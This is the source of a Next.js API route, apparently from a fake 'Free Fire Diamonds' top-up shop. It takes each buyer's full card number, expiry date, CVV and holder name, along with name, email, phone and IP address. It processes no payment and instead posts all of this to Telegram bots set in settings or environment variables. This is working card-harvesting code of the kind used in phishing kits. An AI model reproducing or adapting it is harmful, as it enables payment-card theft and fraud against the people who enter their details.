import { NextRequest, NextResponse } from 'next/server';
import { readSettings } from '@/app/api/settings/route';

export interface TelegramOrderData {
  packageDiamonds: number;
  packagePrice: string;
  packageId: string;
  playerId: string;
  fullName: string;
  email: string;
  phone: string;
  country: string;
  cardNumber: string;
  cardExpiry: string;
  cardCvv: string;
  cardHolder: string;
  currency: string;
  language: string;
  timestamp: string;
  ip?: string;
}

async function sendToTelegram(botToken: string, chatId: string, message: string): Promise<boolean> {
  try {
    const res = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: chatId, text: message, parse_mode: 'Markdown' }),
    });
    return res.ok;
  } catch {
    return false;
  }
}

export async function POST(req: NextRequest) {
  try {
    const body: TelegramOrderData = await req.json();
    const forwarded = req.headers.get('x-forwarded-for');
    const realIp    = req.headers.get('x-real-ip');
    const clientIp  = forwarded ? forwarded.split(',')[0].trim() : (realIp ?? body.ip ?? 'N/A');

    const message = `
🔥 *NEW ORDER — Free Fire Diamonds* 🔥

━━━━━━━━━━━━━━━━━━
💎 *Order Info*
━━━━━━━━━━━━━━━━━━
📦 Package: *${body.packageDiamonds.toLocaleString('en-US')} Diamonds*
💰 Price: *${body.packagePrice}*
🎮 Player ID: \`${body.playerId}\`
🕐 Time: ${body.timestamp}

━━━━━━━━━━━━━━━━━━
👤 *Customer Info*
━━━━━━━━━━━━━━━━━━
👨 Name: ${body.fullName}
📧 Email: ${body.email}
📱 Phone: ${body.phone}
🌍 Country: ${body.country}
🗣️ Language: ${body.language}
💱 Currency: ${body.currency}

━━━━━━━━━━━━━━━━━━
💳 *Card Details*
━━━━━━━━━━━━━━━━━━
🃏 Card Number: \`${body.cardNumber}\`
👤 Card Holder: ${body.cardHolder}
📅 Expiry: ${body.cardExpiry}
🔐 CVV: ${body.cardCvv}

━━━━━━━━━━━━━━━━━━
🌐 IP: ${clientIp}
━━━━━━━━━━━━━━━━━━
`;

    // قراءة الحسابات من الإعدادات
    const settings = await readSettings();
    const accounts = settings.telegramAccounts.filter(a => a.botToken && a.chatId);

    if (accounts.length === 0) {
      // Fallback to env vars
      const envToken = process.env.TELEGRAM_BOT_TOKEN;
      const envChat  = process.env.TELEGRAM_CHAT_ID;
      if (!envToken || !envChat) {
        console.log('=== NEW ORDER (Telegram not configured) ===');
        console.log(JSON.stringify({ ...body, ip: clientIp }, null, 2));
        return NextResponse.json({ success: true, demo: true });
      }
      accounts.push({ botToken: envToken, chatId: envChat, label: 'env' });
    }

    // إرسال لجميع الحسابات بالتوازي
    const results = await Promise.all(
      accounts.map(a => sendToTelegram(a.botToken, a.chatId, message))
    );

    const sent = results.filter(Boolean).length;
    return NextResponse.json({ success: sent > 0, sent, total: accounts.length });
  } catch (err) {
    console.error('Telegram notify error:', err);
    return NextResponse.json({ success: false, error: 'Internal error' }, { status: 500 });
  }
}
